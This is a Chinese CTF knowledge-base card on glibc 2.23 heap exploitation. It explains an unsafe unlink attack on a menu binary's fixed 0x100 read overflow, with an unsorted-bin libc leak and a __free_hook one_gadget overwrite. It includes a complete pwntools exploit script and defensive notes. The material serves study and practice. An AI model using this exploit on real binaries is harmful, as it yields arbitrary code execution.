---
id: binary-pwn-heap-glibc223-unsafe-unlink-chunks-array-freehook-onegadget
title: glibc 2.23 堆溢出 unsafe unlink：固定 read(0x100) 溢写伪造 0x80 块 fd=buf-0x18/bk=buf-0x10 劫持 buf 数组，unsorted bin 泄 libc 后写 __free_hook=one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: glibc223-unsafe-unlink-chunks-array-freehook-onegadget
tags:
- pwn
- heap
- unsafe-unlink
- glibc223
- unsorted-bin
- freehook
- onegadget
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1395
  verified_at: '2026-12-19T20:39:00+08:00'
  notes: 已对照原文核对：take_note 固定 read 0x100 堆溢出、unsorted 泄 libc、伪造块 fd/bk=buf-0x18/-0x10、unlink 后 buf[0]=__free_hook 写 one_gadget 0x4526a、free(/bin/sh) 与 exp 一致；卡内已注明正文口述 GOT 与 exp 的差异；dedup 候选为同族不同链；无版本信息。
url: /docs/binary/pwn/heap/binary-pwn-heap-glibc223-unsafe-unlink-chunks-array-freehook-onegadget/
draft: false
kb_aliases:
- unsafe unlink 劫持 buf 数组
- 固定 read 0x100 堆溢出 unlink
- fd=buf-0x18 bk=buf-0x10
- unlink 写 __free_hook
- main_arena+88 泄 libc
---

## 一句话结论

一个只能“按编号改内容、内容读取固定 `read(0, buf[i], 0x100)`”的菜单堆题（glibc 2.23、No PIE、Partial RELRO）：create 0x80 的 chunk 后 free 再申请回同一地址，show 可打印 unsorted bin 残留的 `main_arena+88` 泄出 libc；随后用 `take(0, p64(0)+p64(0x81)+p64(buf-0x18)+p64(buf-0x10)+"a"*0x60+p64(0x80)+p64(0x90))` 在 chunk0 内伪造空闲块并把 chunk1 的 size 改成 0x90（清 P 位）、free chunk1 触发 unsafe unlink 把全局 `buf[0]` 改成 `buf-0x18`，再把 `buf[0]` 覆写为 `__free_hook`、写入 one_gadget，最后 free 一个内容为 `/bin/sh\x00` 的 chunk 得 shell。

## 原理

- **菜单**：`main` 循环 `menu(); scanf("%d", &v3);`。四个功能：`touch()` 按编号新建 size∈[0,512] 的 chunk 并存入全局 `buf[10]`；`take_note()` 取编号后 `read(0, buf[v1], 0x100uLL)`——读取长度固定 0x100，与 chunk 实际大小无关（本文所利用的溢出点）；`delete()` `free(buf[v1])` 后把 `buf[v1] = 0`（无 UAF）；`show()` 打印 `buf[v1]` 内容。
- **unsorted bin 泄露**：`touch(0x80)` 两次 → `delete(0)`（0x80 chunk 进 unsorted bin，fd/bk = main_arena+88）→ 再 `touch(0x80)` 重新拿到同一地址 → `take(0, "\xff"*8)` 后 `show(0)`，因为 `%s` 不受 8 字节限制继续打印到残留的 fd/bk，得到 `main_arena+88`；`malloc_hook = leak - 0x58 - 0x10`（88 + 0x10），`libc_base = malloc_hook - libc.symbols["__malloc_hook"]`（libc 2.23：`__malloc_hook = main_arena - 0x10`）。
- **堆布局与伪造块**：再建 3 个 0x80 chunk（0/1/2），`take(0, payload)` 在 chunk0 的 0x80 用户区里写下：
  `p64(0) + p64(0x81) + p64(fd) + p64(bk) + b"a"*0x60`（假块头：prev_size 0、size 0x81、fd/bk），紧接着的 `p64(0x80) + p64(0x90)` 溢出覆盖 chunk1 的 `prev_size=0x80` 与 `size=0x90`（**P 位=0**）。
- **unlink 触发与自指校验**：`delete(1)` 时 `_int_free` 看到 chunk1 的 `prev_inuse==0`，按 `prev_size=0x80` 找到前块（chunk0）并 `unlink`。glibc 2.23 的 unlink 有 `if (FD->bk != P || BK->fd != P) malloc_printerr(...)` 校验，但 `FD->bk`＝`*(fd+0x18)`、`BK->fd`＝`*(bk+0x10)` 都指向全局 `buf` 数组的首格——此刻 `buf[0]` 恰好保存着 chunk0 的地址 P，所以 `FD=buf-0x18`、`BK=buf-0x10` 同时满足 `*(buf) == P` 两个检查；随后 `FD->bk = BK` 与 `BK->fd = FD` 把 `*(buf)` 先写成 `buf-0x10` 再写成 `buf-0x18`，最终 `buf[0] = buf-0x18`。
- **任意写与 getshell**：`buf[0]` 变成 `buf-0x18` 后再 `take(0, p64(0)*3 + p64(addr))`：写指针从 `buf-0x18` 起写 4 个 qword，第 4 个正好落在 `buf[0]`，把它设为 `__free_hook`（`free = libc_base + libc.symbols["__free_hook"]`）；`take(0, p64(one))` 即向 `*(buf[0])=__free_hook` 写入 `one_gadget`（例 `libc_base + 0x4526a`）；`take(2, "/bin/sh\x00")` 后 `delete(2)` 调用 `free("/bin/sh")` 触发 `__free_hook` 的 one_gadget 得 shell。
- **原文文字与 exp 的差别**：正文口述“改 free 的 got 表为 system”，但 exp 实际是 `fd=bss-3*8; bk=fd+8` 后用 `buf[0] = __free_hook`、写 one_gadget（`0x4526a`），未写 GOT；同族的另一种收尾才是覆写 `free@got=system` 后 free 内容为 `/bin/sh` 的块。
- **为什么能成**：`read(0, p, 0x100)` 固定长度使小 chunk 可溢出邻居头；P 位为 0 才能让 free 走 backward consolidation → unlink；`buf[0]==P` 使自指检查自然通过；No PIE/Partial RELRO 与 glibc 2.23 的 hook 可写补齐任意写收尾。

## 触发条件

- glibc 2.23（无 tcache；`__free_hook`/`__malloc_hook` 可写）；64 位、No PIE、Partial RELRO、Canary/NX 不阻挡（本链不依赖栈溢出）。
- 存在可固定长度 overwrite 的堆输入（read 长度 > 实际 chunk 大小），且 free 后不校验 more 元数据；全局 chunk 指针数组的地址固定（bss），其中 `buf[0]` 在 unlink 时等于被伪造块的指针 P。
- 有 show/leak（打印 chunk 内容）泄 unsorted bin；有分配/释放/改内容的完整菜单。

## 利用步骤

1. `checksec` 确认 amd64、No PIE、Partial RELRO；反编译：`take_note` 固定 `read(..., 0x100)`，`delete` 置空指针，`touch` 大小 0..512，`buf` 为 bss 数组。
2. 泄 libc：`touch(0x80); touch(0x80); delete(0); touch(0x80)`（新块的地址即 chunk0）→ `take(0, "\xff"*8)` → `show(0)` → `recvuntil("\xff"*8)` 后收 6 字节得 `main_arena+88` → `malloc_hook=leak-0x58-0x10; libc_base=malloc_hook-__malloc_hook; one=libc_base+0x4526a; free_hook=libc_base+__free_hook`。
3. `delete(1); delete(0)` 清掉两个 0x80 块。
4. 重摆 3 个 0x80 chunk（0/1/2）并分别写入填充；`take(0, payload)`：`payload = p64(0)+p64(0x81)+p64(buf-3*8)+p64(buf-3*8+8)+b"a"*0x60+p64(0x80)+p64(0x90)`。
5. `delete(1)` 触发 unlink，`buf[0]` 被改成 `buf-0x18`。
6. `take(0, p64(0)*3 + p64(free_hook))` 把 `buf[0]` 设为 `__free_hook`；`take(0, p64(one))` 写入 one_gadget；`take(2, "/bin/sh\x00")`；`delete(2)` 得 shell。

## PoC

按原文 exp 精简重写（占位函数名，地址按实际 ELF/libc 替换；未执行）：

```python
from pwn import *
elf = ELF("./pwn"); libc = ELF("./libc-2.23.so")
p = process("./pwn")
def touch(size): ...      # 菜单 1 + 输入 size
def delete(i): ...        # 菜单 2 + 输入编号
def show(i): ...          # 菜单 3 + 输入编号
def take(i, data): ...    # 菜单 4 + 编号 + sda(data)

# 1) unsorted bin 泄露
touch(0x80); touch(0x80); delete(0); touch(0x80)
take(0, b"\xff"*8); show(0)
leak = u64(p.recvuntil(b"\x7f")[-6:].ljust(8, b"\x00"))
malloc_hook = leak - 0x58 - 0x10
libc_base = malloc_hook - libc.symbols["__malloc_hook"]
one = libc_base + 0x4526a
free_hook = libc_base + libc.symbols["__free_hook"]
delete(1); delete(0)

# 2) unsafe unlink 劫持 buf[0]
BUF = 0x6020c0                      # 全局 buf 数组地址
touch(0x80); take(0, b"a"*0x80)
touch(0x80); take(1, b"b"*0x80)
touch(0x80); take(2, b"c"*0x80)
fd, bk = BUF - 3*8, BUF - 3*8 + 8
payload  = p64(0) + p64(0x81) + p64(fd) + p64(bk) + b"a"*0x60
payload += p64(0x80) + p64(0x90)    # 覆盖 chunk1 的 prev_size / size（P=0）
take(0, payload)
delete(1)                           # 触发 unlink -> buf[0] = BUF-0x18

# 3) __free_hook = one_gadget -> shell
take(0, p64(0)*3 + p64(free_hook))
take(0, p64(one))
take(2, b"/bin/sh\x00")
delete(2)
p.interactive()
```

## 变体与关联

- 同族 unsafe unlink 卡：[[binary-pwn-heap-glibc223-unsafe-unlink-chunks-array-got-system]]（同为 glibc 2.23、固定长度堆溢出 + `fd/bk=数组-0x18/-0x10`，差异是收尾走 `free@got=puts@plt` 泄露后再 `system`）、[[binary-pwn-heap-bamboobox-change-overflow-unlink-global-ptr-got-onegadget]]（change 按用户新长度溢出）、[[binary-pwn-heap-offbyone-unlink-check-bypass-descptr-rewrite-arb-rw-freehook-system]]、[[binary-pwn-heap-glibc235-offby-null-unlink-bss-size-array-largebin-apple2-stderr]]。
- 关联：[[binary-pwn-heap-glibc223-uaf-fastbin-dup-malloc-hook-realloc-onegadget]]（同版本另一条 unsorted 泄 + fastbin dup 打 hook）。
- 变体：收尾可改 `free@got=system` 或 `__malloc_hook`；P 位清 0 的写法可换成 off-by-null；伪造块可放在别的 chunk 内（prev_size 指向它）；glibc 2.29+ 的 unlink/校验更严，需换 House of 系列或 tcache 路线。
- 边界：要求 unlink 发生时 `buf[0]` 就等于 P（假块地址）才能过 `FD->bk==P && BK->fd==P`；有 tcache 时 0x80 块不会进 unsorted；Full RELRO 下 GOT 收尾不成立但 `__free_hook` 仍可用。

## 检测与防御

- 代码审计：`read`/`memcpy` 长度必须按实际分配大小，不可用固定常数；free 后置空指针并对 prev_size/size 做 sanity check 之外的边界校验；全局 chunk 数组不直接暴露、增加 magic。
- 加固：升级 glibc 到带 tcache 与更强 unlink/console 检查的版本；PIE + Full RELRO；编译时 `-D_FORTIFY_SOURCE` 不会管 `read` 但代码上应改 `read(fd, p, size)`。
- CTF 检测思路：unlink 后确认 `buf[0]` 变为 `buf-0x18`、后续写命中 `__free_hook` 而非 0；调试可见 fake chunk 的 fd/bk 指回全局 `buf` 附近、chunk1 size 的 P 位为 0。
